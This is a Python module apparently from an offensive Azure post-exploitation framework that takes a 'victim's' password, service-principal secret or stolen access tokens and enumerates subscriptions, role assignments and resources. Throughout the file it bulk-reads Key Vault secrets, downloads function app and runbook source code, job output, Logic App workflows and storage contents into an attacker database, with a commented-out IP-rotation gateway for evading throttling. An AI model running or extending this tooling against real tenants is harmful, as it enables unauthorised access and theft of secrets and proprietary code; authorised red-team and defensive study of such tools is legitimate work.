import msal, threading, requests , json, base64
from time import sleep
from vajra import db
from vajra.models import  *
from msal import PublicClientApplication
from requests.adapters import Retry
from vajra.azure.enumeration.json.api_versons import api_version
from concurrent.futures import ThreadPoolExecutor, as_completed
from vajra.azure.specific.storageexplorer import *
from vajra.azure.enumeration.roles.roledefinations import roledefinations
import concurrent.futures
from requests.adapters import HTTPAdapter
from requests_ip_rotator  import ApiGateway
from vajra.azure.enumeration.keyVaultFunctions import *

#gateway = ApiGateway("https://management.azure.com/")
#gateway.start()
session = requests.Session()

class azureAzServiceEnum():
    retries = Retry(total=50, backoff_factor=0.1, status_forcelist=[500, 502, 503, 504])
    adapter = HTTPAdapter(max_retries=retries)
    session.mount('http://', adapter)
    session.mount('https://', adapter)
    #session.mount('https://management.azure.com/', gateway)

    def flushPreviousdata(uuid, username):
        db.session.query(azureEnumResourcesGroups).filter_by(uuid=uuid, username=username).delete()
        db.session.query(azureEnumSubscriptions).filter_by(uuid=uuid, username=username).delete()
        db.session.query(azureEnumResources).filter_by(uuid=uuid, username=username).delete()
        db.session.query(azureEnumUsers).filter_by(uuid=uuid, username=username).delete()
        db.session.query(azureEnumUserRoleAssignments).filter_by(uuid=uuid, victim=username).delete()
        db.session.query(azureFunctionApps).filter_by(uuid=uuid, victim=username).delete()
        db.session.query(azureAutomationAccountJobs).filter_by(uuid=uuid, victim=username).delete()
        db.session.query(azureAutomationAccount).filter_by(uuid=uuid, victim=username).delete()
        db.session.query(azureStorageAccountExp).filter_by(uuid=uuid, victim=username).delete()
        db.session.query(azureLogicAppsWorkflow).filter_by(uuid=uuid, victim=username).delete()
        db.session.query(azureKeyVault).filter_by(uuid=uuid, victim=username).delete()
        db.session.query(azureLogicAppsWorkflow).filter_by(uuid=uuid, victim=username).delete()
        db.session.commit()

    def apiCall(uuid, url, method, contentType, data, accessToken):
        # admin = Admin.query.filter_by(id=uuid).first()
        # admin.azureUsage = admin.azureUsage + 1
        # db.session.commit()
        headers = {"Authorization": "Bearer " + accessToken, "Content-Type": contentType}
        url = "https://management.azure.com/" + url

        if method == "GET":
            req = session.get(url, headers=headers, timeout=100)
            return req
        elif method == "POST":
            req = session.post(url, headers=headers, data=data)
            return req
        elif method == "PUT":
            req = session.put(url, headers=headers, data=data)
            return req
        elif method == "PATCH":
            req = session.patch(url, headers=headers, data=data)
            return req            
        elif method == "DELETE":
            req = session.delete(url, headers=headers)
            return req

    def json_to_vertical_table(data):
        table_html = '<table class="table table-hover table-bordered table-dark mb-0">\n'
        
        for key in data:
            if data[key] == None or data[key] == []:
                continue
            if key == "assignedPlans" or key == "provisionedPlans":
                continue
            table_html += f'<tr><td style=\'white-space: pre-wrap;\'>{key}</td><td>{data[key]}</td></tr>\n'
        table_html += '</table>'
        return table_html
    
    def extract_oid_from_jwt(token):
    # split the token into its three parts
        header, payload, signature = token.split('.')

        # decode the payload from base64url
        decoded_payload = base64.urlsafe_b64decode(payload + '=' * (-len(payload) % 4))

        # convert the decoded payload to a JSON object
        payload_obj = json.loads(decoded_payload)

        # extract the value of the 'oid' claim from the payload object
        oid = payload_obj.get('oid')

        # return the oid value as a string
        return str(oid)

    # Define a function to retrieve the value of a secret, key, or certificate
    def get_secret_value(item_type, item_name, headers, key_vault_url):
        item_url = f"{key_vault_url}/{item_type}/{item_name}?api-version=7.2"
        item_response = requests.get(item_url, headers=headers)
        if item_response.status_code == 200:
            return item_response.json()["value"]
        else:
            return None

    # Define a function to retrieve a list of all secrets, keys, and certificates from the Key Vault
    def get_all_secrets(key_vault_url, headers):
        secrets, keys, certificates = [], [], []
        
        # Retrieve a list of all secrets
        secrets_url = f"{key_vault_url}/secrets?api-version=7.2"
        secrets_response = requests.get(secrets_url, headers=headers)
        if secrets_response.status_code == 200:
            secrets_json = secrets_response.json()
            
            for s in secrets_json["value"]:
                secret_name = s["id"].split("/")[-1]
                secret_value = azureAzServiceEnum.get_secret_value("secrets", secret_name, headers, key_vault_url)
                secrets.append({secret_name:secret_value})

            # Return a combined list of all secrets, keys, and certificates
        results = {"secrets": secrets, "keys":keys, "certificates":certificates}
        return results


    def listKeyVaults(uuid, token, vaultName, resourceGroupName, subscriptionId, username):
        if "keyvault" not in token:
            resource = azureEnumResources.query.filter_by(uuid=uuid, username=username, subscriptionId=subscriptionId, resourceName=vaultName).first()
            resource.internalData = "Key vault access token not found due which I can't try to read secrets."
            db.session.commit()
            return

        keys = json.dumps(KeyVaultKeys(vaultName, token))
        secrets = json.dumps(keyvaultSecrets(vaultName, token))
        certificates = json.dumps(keyvaultCertificates(vaultName, token))

        db.session.add(azureKeyVault(uuid=uuid, 
                                     victim=username, 
                                     subscriptionId=subscriptionId, 
                                     resource_group=resourceGroupName,
                                     vault_name=vaultName,
                                     keys = keys,
                                     secrets = secrets,
                                     certificates = certificates 
                                     ))
        db.session.commit()


    def getFunctionapp(uuid, token, func_url, username, resource_group, subscriptionId, resourceName):
        def get_function_code(uuid, func_url, name, token, resource_group, subscriptionId, resourceName):
            
            funcs = azureAzServiceEnum.apiCall(uuid, f"{func_url}/hostruntime/admin/vfs/{name}/?relativePath=1&api-version=2018-11-01", 'GET', None, "", token)
            
            
            if funcs.status_code == 200:
                for func in funcs.json():
                    file_name = func["name"]
                    code_url = azureAzServiceEnum.apiCall(uuid, f"{func_url}/hostruntime/admin/vfs/{name}/{file_name}?relativePath=1&api-version=2018-11-01", 'GET', None, "", token)
                    if code_url.status_code == 200:
                        db.session.add(azureFunctionApps(uuid =uuid,
                                                        victim = username,
                                                        function_app = resourceName,
                                                        file_name = file_name,
                                                        functions = name,
                                                        code = str(code_url.text),
                                                        resource_group = resource_group,
                                                        subscriptionId = subscriptionId
                                          ))
                        db.session.commit()
        
        function_url = f'{func_url}/functions?api-version=2021-02-01'

        response = azureAzServiceEnum.apiCall(uuid, f"{function_url}", 'GET', None, "", token["management"])
        
        if response.status_code == 200:
            functions = response.json()
            with concurrent.futures.ThreadPoolExecutor(max_workers=5) as executor:
                futures = []
                for function in functions["value"]:
                    name = function["name"].split("/")[-1]
                    futures.append(executor.submit(get_function_code, uuid, func_url, name, token["management"], resource_group, subscriptionId, resourceName))
                for future in concurrent.futures.as_completed(futures):
                    result = future.result()
                    if result:
                        pass


    def getAutomationAccountsRunbooks(uuid, token, Id, username, resourceGroupName, subscriptionId, resourceName):
        def get_job_details(uuid, job_id, runbookName,access_token, resourceName, username):
            # Get the job details
            response = azureAzServiceEnum.apiCall(uuid, f"{job_id}?api-version=2019-06-01", 'GET', None, "", access_token)
            job_details = response.json()

            # Get the job output
            response = azureAzServiceEnum.apiCall(uuid, f"{job_id}/output?api-version=2019-06-01", 'GET', None, "", access_token)
            job_output = response.text

            # Get Steams
            response = azureAzServiceEnum.apiCall(uuid, f"{job_id}/streams?api-version=2022-08-08", 'GET', None, "", access_token)
            streams = response.json()

            stream_output = []
            # Get the job errors
            for stream in streams["value"]:
                streamtype = stream["properties"]["streamType"]
                streamSummary = stream["properties"]["summary"]
                streamtime = stream["properties"]["time"]
                stream_output.append({"streamtype":streamtype,"streamSummary":streamSummary,"streamtime":streamtime})

            table_html = '<table class="table table-hover table-dark mb-0" ><thead><tr>'

            if stream_output != []:
                # create header row
                for key in stream_output[0].keys():
                    table_html += f'<th>{key}</th>'
                table_html += '</tr></thead><tbody>'

                # create data rows
                for row in stream_output:
                    table_html += '<tr>'
                    for value in row.values():
                        if value is None:
                            value = ""
                        table_html += f'<td style="white-space: pre-wrap;">{value}</td>'
                    table_html += '</tr>'
                    
                table_html += '</tbody></table>'
                stream_table_html = table_html
            else:
                stream_table_html = ""

            JobID = job_id
            runbookName = runbookName
            Status = str(job_details['properties']['status'])
            Start_Time = str(job_details['properties']['startTime'])
            End_Time = str(job_details['properties'].get('endTime'))

            insertJobs = azureAutomationAccountJobs(uuid = uuid,
                                                    victim = username,
                                                    JobID = JobID,
                                                    runbookName = runbookName,
                                                    Status = Status,
                                                    Start_Time = Start_Time,
                                                    End_Time = End_Time,
                                                    Output = job_output,
                                                    streams = stream_table_html,
                                                    resource_group = resourceGroupName,
                                                    subscriptionId = subscriptionId,
                                                    AccountName = resourceName
                                                    )
            db.session.add(insertJobs)
            db.session.commit()
            
        def get_automation_account_jobs_details(uuid, access_token, Id, resourceName, username):
            # Get all jobs in the automation account
            headers = {"Authorization": f"Bearer {access_token}"}
            response = azureAzServiceEnum.apiCall(uuid, f"{Id}/jobs?api-version=2019-06-01", 'GET', None, "", access_token)
            
            jobs = response.json()

            # Create a list of threads to execute the get_job_details function
            threads = []
            for job in jobs["value"]:
                job_id = job["id"]
                runbookName = job["properties"]["runbook"]["name"]
                thread = threading.Thread(target=get_job_details, args=(uuid, job_id, runbookName, access_token, resourceName, username))
                threads.append(thread)

            # Start the threads and wait for them to finish
            for thread in threads:
                thread.start()

            for thread in threads:
                thread.join()


        def getRunbookCode(uuid, token, Id, username, resourceGroupName, subscriptionId, resourceName, data):
            id = data["id"]
            name = data["name"]
            runbookType = data["properties"]["runbookType"]
            state = data["properties"]["state"]
            if state == "New":
                runbook = azureAzServiceEnum.apiCall(uuid, f"{id}/draft/content?api-version=2015-10-31", 'GET', None, "", token["management"])
            else:
                runbook = azureAzServiceEnum.apiCall(uuid, f"{id}/content?api-version=2015-10-31", 'GET', None, "", token["management"])

            db.session.add(azureAutomationAccount(uuid=uuid, victim=username, automationAccount=resourceName, runbookType=runbookType,
                                                  state=state, runbook=name, code=str(runbook.text), resource_group=resourceGroupName, 
                                                  subscriptionId=subscriptionId))
            db.session.commit()
        
        th = threading.Thread(target=get_automation_account_jobs_details, args=(uuid, token["management"], Id, resourceName, username))
        th.start()

        response = azureAzServiceEnum.apiCall(uuid, f"{Id}/runbooks?api-version=2022-06-30-preview", 'GET', None, "", token["management"])
        if response.status_code == 200:
            res = response.json()
            with concurrent.futures.ThreadPoolExecutor(max_workers=5) as executor:
                futures = []
                for data in res["value"]:
                    futures.append(executor.submit(getRunbookCode, uuid, token, Id, username, resourceGroupName, subscriptionId, resourceName, data))
                for future in concurrent.futures.as_completed(futures):
                    result = future.result()
                    if result:
                        pass

        th.join()

    def getLogicAppWorkFlow(uuid, token, Id, username, resourceGroupName, subscriptionId, logicAppName):
        headers = {"Authorization": f"Bearer {token}"}
        response = azureAzServiceEnum.apiCall(uuid, f"{Id}/hostruntime/runtime/webhooks/workflow/api/management/workflows?api-version=2018-11-01", 'GET', None, "", token["management"])
        if response.status_code != 200:
            return
        workflows = response.json()
        for workflow in workflows:
            workflowName = workflow["name"]
            response = azureAzServiceEnum.apiCall(uuid, f"{Id}/workflows/{workflowName}?api-version=2018-11-01", 'GET', None, "", token["management"])
            if response.status_code == 200:
                workflowData = json.dumps(response.json()["properties"]["files"]["workflow.json"])
                db.session.add(azureLogicAppsWorkflow(uuid=uuid, victim=username, workflowName=workflowName, workflowData=workflowData, 
                                                      resource_group=resourceGroupName, subscriptionId=subscriptionId, logicAppName=logicAppName))
                db.session.commit()

    # def listResourcesInGroups(uuid, token, username, subscriptionId, resourceGroupName):
    #     response = azureAzServiceEnum.apiCall(uuid, f"subscriptions/{subscriptionId}/resourceGroups/{resourceGroupName}/resources?api-version=2021-04-01", 'GET', None, "", token["management"])
    #     if response.status_code == 403:
    #         return
    #     response = response.json()
        
    #     def getResourceDetails(data):
    #         resourceName = data["name"]
            
    #         Type = data["type"]
    #         location = data["location"]
    #         Id = data['id']
    #         kind = ""
    #         if "kind" in data:
    #             kind = data["kind"]
    #         api_ver = api_version[Type.split("/")[0].lower()]
    #         data = azureAzServiceEnum.apiCall(uuid, f"{Id}?api-version={api_ver}", 'GET', None, "", token["management"])
    #         if data.status_code == 400:
    #             try:
    #                 supported_api_versions = data.json()['error']['message'].split("supported api-versions are '")[1].split("'")[0]
    #                 first_version = supported_api_versions.split(',')[0].strip()
    #                 data = azureAzServiceEnum.apiCall(uuid, f"{Id}?api-version={first_version}", 'GET', None, "", token["management"])
    #             except Exception as e:
    #                 print("getResourceDetails1: " + str(e))
    #         try:
    #             db.session.add(azureEnumResources(uuid=uuid,
    #                                               username=username,
    #                                               kind = kind,
    #                                               resourceGroupName=resourceGroupName, 
    #                                               subscriptionId=subscriptionId, 
    #                                               resourceName=resourceName, 
    #                                               type=Type, 
    #                                               location=location, 
    #                                               jsonOutput=json.dumps(data.json(), indent=4))
    #                                             )
    #             db.session.commit()
    #         except Exception as e:
    #             print("getResourceDetails2: " + str(e))

    #         if Type == "Microsoft.Automation/automationAccounts":
    #             azureAzServiceEnum.getAutomationAccountsRunbooks(uuid, token, Id, username, resourceGroupName, subscriptionId, resourceName)

    #         if Type == "Microsoft.Web/sites" and kind == "functionapp":
    #             azureAzServiceEnum.getFunctionapp(uuid, token, Id, username, resourceGroupName, subscriptionId, resourceName)

    #         if Type == "Microsoft.KeyVault/vaults":
    #             azureAzServiceEnum.listKeyVaults(uuid, token, resourceName, resourceGroupName, subscriptionId, username)

    #         if kind == "functionapp,workflowapp":
    #             azureAzServiceEnum.getLogicAppWorkFlow(uuid, token, Id, username, resourceGroupName, subscriptionId, resourceName)


    #     processes = []
    #     with ThreadPoolExecutor(max_workers=10) as executor:
    #         for data in response["value"]:
    #             processes.append(executor.submit(getResourceDetails, data))
    #     for task in as_completed(processes):
    #         (task.result())
            

    def listResourceGroups(uuid, token, username, subscriptionId):
        response = azureAzServiceEnum.apiCall(uuid, f"subscriptions/{subscriptionId}/resourcegroups?api-version=2021-04-01", 'GET', None, "", token["management"])
        if response.status_code == 403:
            return
        response = response.json()
        threads = []
        for data in response["value"]:
            GroupName = data["name"]
            location = data["location"]
            try:
                db.session.add(azureEnumResourcesGroups(uuid=uuid, username=username, resourceGroupName=GroupName, subscriptionId=subscriptionId, location=location))
                db.session.commit()
            except Exception as e:
                print("listResourceGroups: " + str(e))
                db.session.rollback()
            
            
            thread = threading.Thread(target=azureAzServiceEnum.listResourcesInGroups, args=(uuid, token, username, subscriptionId, GroupName))
            threads.append(thread)

        # Start the threads and wait for them to finish
        for thread in threads:
            thread.start()

        for thread in threads:
            thread.join()

    def getAllResources(uuid, token, username, subscriptionId):
        response = azureAzServiceEnum.apiCall(uuid, f"subscriptions/{subscriptionId}/resources?$top=999&api-version=2021-04-01", 'GET', None, "", token["management"])
        if response.status_code == 403:
            return
        response = response.json()
        def getResourceDetails(data):
            resourceName = data["name"]
            resourceGroupName =  data['id'].split("resourceGroups/")[1].split("/")[0]
            try:
                # Check if the resource group name already exists
                existing_entry = azureEnumResourcesGroups.query.filter_by(resourceGroupName=resourceGroupName).first()
                
                # If it doesn't exist, add it to the session
                if not existing_entry:
                    db.session.add(azureEnumResourcesGroups(
                        uuid=uuid,
                        username=username,
                        resourceGroupName=resourceGroupName,
                        subscriptionId=subscriptionId
                    ))
                    db.session.commit()
            except Exception as e:
                print("listResourceGroups: " + str(e))
                db.session.rollback()

                
            Type = data["type"]
            location = data["location"]
            Id = data['id']
            kind = ""
            if "kind" in data:
                kind = data["kind"]
            api_ver = api_version[Type.split("/")[0].lower()]
            data = azureAzServiceEnum.apiCall(uuid, f"{Id}?api-version={api_ver}", 'GET', None, "", token["management"])
            if data.status_code == 400:
                try:
                    supported_api_versions = data.json()['error']['message'].split("supported api-versions are '")[1].split("'")[0]
                    first_version = supported_api_versions.split(',')[0].strip()
                    data = azureAzServiceEnum.apiCall(uuid, f"{Id}?api-version={first_version}", 'GET', None, "", token["management"])
                except Exception as e:
                    print("getResourceDetails1: " + str(e))
            try:
                db.session.add(azureEnumResources(uuid=uuid,
                                                  username=username,
                                                  kind = kind,
                                                  resourceGroupName=resourceGroupName, 
                                                  subscriptionId=subscriptionId, 
                                                  resourceName=resourceName, 
                                                  type=Type, 
                                                  location=location, 
                                                  jsonOutput=json.dumps(data.json(), indent=4))
                                                )
                db.session.commit()
            except Exception as e:
                print("getResourceDetails2: " + str(e))

            if Type == "Microsoft.Automation/automationAccounts":
                azureAzServiceEnum.getAutomationAccountsRunbooks(uuid, token, Id, username, resourceGroupName, subscriptionId, resourceName)

            if Type == "Microsoft.Web/sites" and "functionapp" in kind:
                
                azureAzServiceEnum.getFunctionapp(uuid, token, Id, username, resourceGroupName, subscriptionId, resourceName)

            if Type == "Microsoft.KeyVault/vaults":
                azureAzServiceEnum.listKeyVaults(uuid, token, resourceName, resourceGroupName, subscriptionId, username)

            if kind == "functionapp,workflowapp":
                azureAzServiceEnum.getLogicAppWorkFlow(uuid, token, Id, username, resourceGroupName, subscriptionId, resourceName)
            
            if kind == "functionapp,workflowapp":
                azureAzServiceEnum.getLogicAppWorkFlow(uuid, token, Id, username, resourceGroupName, subscriptionId, resourceName)

        processes = []
        with ThreadPoolExecutor(max_workers=10) as executor:
            for data in response["value"]:
                processes.append(executor.submit(getResourceDetails, data))
        for task in as_completed(processes):
            (task.result())        


    def getRoleAssignment(uuid, token, username, subscriptionId, tenantId):
        response = azureAzServiceEnum.apiCall(uuid, F"subscriptions/{subscriptionId}/providers/Microsoft.Authorization/roleAssignments?api-version=2021-04-01-preview", 'GET', None, "", token["management"])
        if response.status_code == 403:
            return
        response = response.json()
        assignments = []
        objectId = {"objectIds": [],"includeDirectoryObjectReferences": True}

        for data in response["value"]:
            roleDefinitionId = data["properties"]["roleDefinitionId"]
            principalId = data["properties"]["principalId"]
            principalType = data["properties"]["principalType"]
            scope = data["properties"]["scope"]
            assignments.append({"roleDefinitionId":roleDefinitionId,"scope":scope, "principalId":principalId, "principalType":principalType})
            objectId["objectIds"].append(principalId)
        
        aadtest = False

        if "aad" in token:
            aadtest = requests.post(f"https://graph.windows.net/{tenantId}/getObjectsByObjectIds?api-version=1.6", headers={"Authorization":"Bearer " + token["aad"]}, json=objectId)
            aadtest = aadtest.status_code

        if aadtest == 200:
            response = requests.post(f"https://graph.windows.net/{tenantId}/getObjectsByObjectIds?api-version=1.6", headers={"Authorization":"Bearer " + token["aad"]}, json=objectId)
            roleDefinitions = azureAzServiceEnum.apiCall(uuid, f"subscriptions/{subscriptionId}/providers/Microsoft.Authorization/roleDefinitions?api-version=2018-01-01-preview", 'GET', None, "", token["management"])
            avaibleRolesList = {}
            if roleDefinitions.status_code == 200:
                for roles in roleDefinitions.json()["value"]:
                    name = roles["name"]
                    roleName = roles["properties"]["roleName"]
                    avaibleRolesList[name] = roleName
            else:
                avaibleRolesList == roledefinations

            realName = {}
            
            for data in response.json()["value"]:
                
                if data["objectType"] == "User":
                    userPrincipalName = data["userPrincipalName"]
                if data["objectType"] == "Group":
                    userPrincipalName = data["displayName"]
                if data["objectType"] == "ServicePrincipal":
                    userPrincipalName = data["appId"] + "<br>" + data["displayName"]

                
                realName[data["objectId"]] = {"name": userPrincipalName}
                realName[data["objectId"]]["objectDetails"] = data

            for data in assignments:
                if data["principalId"] not in realName:
                    continue
                
                html_table = azureAzServiceEnum.json_to_vertical_table(realName[data["principalId"]]["objectDetails"])
                userPrincipalName = realName[data["principalId"]]["name"].split("<br>")[0]
                if data["principalType"] == "ServicePrincipal":
                    displayName = realName[data["principalId"]]["name"].split("<br>")[1]
                else:
                    displayName = ""

                insertRoles = azureEnumUserRoleAssignments(
                    uuid=uuid,
                    victim=username,
                    subscription=subscriptionId,
                    objectId = data["principalId"],
                    objectType = data["principalType"],
                    displayName=displayName,
                    userPrincipalName = userPrincipalName,
                    scope = data["scope"],
                    roleName = str(avaibleRolesList[data["roleDefinitionId"].split("/")[-1]]),
                    ObjectDetails = html_table
                )
                db.session.add(insertRoles)

            db.session.commit()
        
        else:
            for data in response["value"]:
                roleDefinitionId = data["properties"]["roleDefinitionId"].split("/")[-1]
                principalId = data["properties"]["principalId"]
                principalType = data["properties"]["principalType"]
                scope = data["properties"]["scope"]
                html_table = "Can't get object details from just ARM token. <br>If you have user credentials or service principal then use that to get more information."
                oid = azureAzServiceEnum.extract_oid_from_jwt(token["management"])
                
                objectId = principalId
                if oid == principalId:
                    objectId = username
                
                if roleDefinitionId in roledefinations:
                    roleDefinitionId = roledefinations[roleDefinitionId]

                insertRoles = azureEnumUserRoleAssignments(uuid=uuid,victim=username,subscription=subscriptionId,objectId = objectId,
                                                           objectType = principalType,displayName="",userPrincipalName = objectId,scope = scope,
                                                           roleName = str(roleDefinitionId),ObjectDetails = html_table)
                db.session.add(insertRoles)

            db.session.commit()
        
    def listSubscription(uuid, token, username, tenantId):
        response = azureAzServiceEnum.apiCall(uuid, "subscriptions?api-version=2020-01-01", 'GET', None, "", token["management"])
        if response.status_code == 403:
            return
        response = response.json()
        
        for data in response["value"]:
            displayName = data["displayName"]
            subscriptionId = data["subscriptionId"]
            state = data["state"]
            locationPlacementId = data["subscriptionPolicies"]["locationPlacementId"]
            quotaId = data["subscriptionPolicies"]["quotaId"]
            spendingLimit = data["subscriptionPolicies"]["spendingLimit"]

            insertSubscription = azureEnumSubscriptions(uuid=uuid, username=username, displayName=displayName, subscriptionId=subscriptionId, state=state, locationPlacementId=locationPlacementId, quotaId=quotaId, spendingLimit=spendingLimit)
            db.session.add(insertSubscription)
        try:
            db.session.commit()
        except Exception as e:
            print("listSubscription: " + str(e))
            db.session.rollback()

        for data in response["value"]:
            subscriptionId = data["subscriptionId"]
            azureAzServiceEnum.getRoleAssignment(uuid, token, username, subscriptionId, tenantId)
        
        for data in response["value"]:
            subscriptionId = data["subscriptionId"]
            #azureAzServiceEnum.listResourceGroups(uuid, token, username, subscriptionId)
            
            azureAzServiceEnum.getAllResources(uuid, token, username, subscriptionId)


        print("SA starting")
        #Run Scan for Storage Account in last due to throteling                
        resourceses = azureEnumResources.query.filter_by(uuid=uuid, username=username, type="Microsoft.Storage/storageAccounts").all()

        for resource in resourceses:
            resourceName = resource.resourceName
  
            resourceGroupName = resource.resourceGroupName
            subscriptionId = resource.subscriptionId

            list_blobs_and_files(uuid, subscriptionId, token["management"], username, resourceName, resourceGroupName)

            sa_acc = azureStorageAccountExp.query.filter_by(uuid=uuid, account_name=resourceName, victim=username).first()
           

            if sa_acc.containers or sa_acc.fileshares:
                # Update internalData for the corresponding resource if found
                internaldata = azureEnumResources.query.filter_by(uuid=uuid, username=username, resourceGroupName=resourceGroupName, subscriptionId=subscriptionId, resourceName=resourceName).first()
                if internaldata:
                    internaldata.internalData = "True"
                    db.session.commit()

        # Update victim status outside the loop
        victim = azureEnumUsers.query.filter_by(uuid=uuid, username=username).first()
        if victim:
            victim.status = "completed"
            db.session.commit()




# resourceses = azureEnumResources.query.filter_by(uuid="5bd5bab32c98448fa9e8ea4a94109ccf", username="5018b398-c4a0-42ad-873b-adaae9c80c9e", type="Microsoft.Storage/storageAccounts").all()
# for resource in resourceses:
    
#     resourceName = resource.resourceName
#     resourceGroupName = resource.resourceGroupName
#     sa_acc = azureStorageAccountExp.query.filter_by(uuid="5bd5bab32c98448fa9e8ea4a94109ccf", account_name=resourceName, victim="5018b398-c4a0-42ad-873b-adaae9c80c9e").first()
#     #print(type(json.loads(sa_acc.containers)), type(json.loads(sa_acc.fileshares)))
#     if sa_acc.containers or sa_acc.fileshares:
#         print(True)
#         internaldata = azureEnumResources.query.filter_by(uuid="5bd5bab32c98448fa9e8ea4a94109ccf", username="5018b398-c4a0-42ad-873b-adaae9c80c9e", resourceGroupName=resourceGroupName, subscriptionId="887a5e2f-85d1-4170-ae5a-28e46b546cb8", resourceName=resourceName).first()
#         internaldata.internalData = "True"
#         db.session.commit()
#     else:
#         print(False)

    def enum(uuid, token, username, tenantId):
        azureAzServiceEnum.flushPreviousdata(uuid, username)
        try:
            db.session.add(azureEnumUsers(uuid=uuid, username=username, status="progress"))
            db.session.commit()
        except Exception as e:
            print("enum: " + str(e))
            db.session.rollback()

        threading.Thread(target=azureAzServiceEnum.listSubscription, name="Applications", args=(uuid, token, username, tenantId)).start()

        return "success", "Enumeration running in background please refresh the page after few seconds."

    def enumSP(uuid, clientId, clientSecret, tenantId):
        # Create a ClientSecretCredential object
        credential = ClientSecretCredential(
            tenant_id=tenantId,
            client_id=clientId,
            client_secret=clientSecret
        )

        graph = "https://graph.microsoft.com/.default"
        aad = "https://graph.windows.net/.default"
        keyvault = "https://vault.azure.net/.default"
        management = "https://management.azure.com/.default"
        # Acquire access tokens for each client using the ClientSecretCredential
        access_tokens = {
            'graph': credential.get_token(graph).token,
            'aad': credential.get_token(aad).token,
            'keyvault': credential.get_token(keyvault).token,
            'management': credential.get_token(management).token
        }

        try:
            return azureAzServiceEnum.enum(uuid, access_tokens, clientId, tenantId)
        except Exception as e:
            print("enumSP: " + str(e))
            return "error", str(e)        


    def enumCred(uuid, username, password, tenantId):

        # Replace these values with your Azure AD tenant-specific information
        authority = f"https://login.microsoftonline.com/{tenantId}"
        client_id = "1b730954-1685-4b74-9bfd-dac224a7b894"
        scopes = {
            'graph': ['https://graph.microsoft.com/.default'],
            'aad': ['https://graph.windows.net/.default'],
            'keyvault': ['https://vault.azure.net/.default'],
            'management': ['https://management.azure.com/.default']
        }

        # Create a PublicClientApplication object
        app = PublicClientApplication(
            client_id=client_id,
            authority=authority
        )

        # Acquire a token using username and password
        result = None
        accounts = app.get_accounts(username=username)
        if accounts:
            # If a cached account exists, use it
            result = app.acquire_token_silent(scopes="graph", account=accounts[0])
        try:
            if not result:
                tokens = {
                    'graph': app.acquire_token_by_username_password(username=username, password=password, scopes=scopes['graph']),
                    'aad': app.acquire_token_by_username_password(username=username, password=password, scopes=scopes['aad']),
                    'keyvault': app.acquire_token_by_username_password(username=username, password=password, scopes=scopes['keyvault']),
                    'management': app.acquire_token_by_username_password(username=username, password=password, scopes=scopes['management'])
                }

                access_tokens = {
                    'graph': tokens["graph"]['access_token'],
                    'aad':  tokens["aad"]['access_token'],
                    'keyvault':  tokens["keyvault"]['access_token'],
                    'management': tokens["management"]['access_token']
                }
                
            return azureAzServiceEnum.enum(uuid, access_tokens, username, tenantId)
        except Exception as e:
            print("enumCred: " + str(e))
            return "error", str(e)
            try:
                return "error", result["error_description"].split(":")[1].split(".")[0]
            except:
                return "error", str(e)


    def enumToken(uuid, accessTokenARM, accessTokenVault, victim):
        response = azureAzServiceEnum.apiCall(uuid, "subscriptions?api-version=2020-01-01", 'GET', None, "", accessTokenARM)
        
        if response.status_code != 200:
            try:
                msg = response.json()["error"]["message"]
            except:
                msg = "Invalid or Expired Token!"
            return "error", msg
        try:
            token = {"management":accessTokenARM, 
                     "keyvault":accessTokenVault
                    }
            return azureAzServiceEnum.enum(uuid, token, victim, "")
        except:
            return "error", "Invalid or Expired Token!"